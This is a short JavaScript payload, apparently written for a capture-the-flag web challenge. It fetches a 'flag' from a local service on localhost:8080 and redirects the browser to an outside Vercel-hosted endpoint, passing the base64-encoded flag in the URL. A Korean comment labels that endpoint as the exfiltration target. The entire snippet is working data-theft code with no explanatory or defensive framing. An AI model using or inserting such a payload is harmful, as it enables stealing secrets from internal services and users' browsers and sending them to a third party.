fetch("http://localhost:8080/flag")
  .then(r => r.text())
  .then(flag => {
    // 유출용 endpoint로 전송
    location.href = "https://flask-hello-world-beta-tawny.vercel.app/leak?" + btoa(flag);
  });
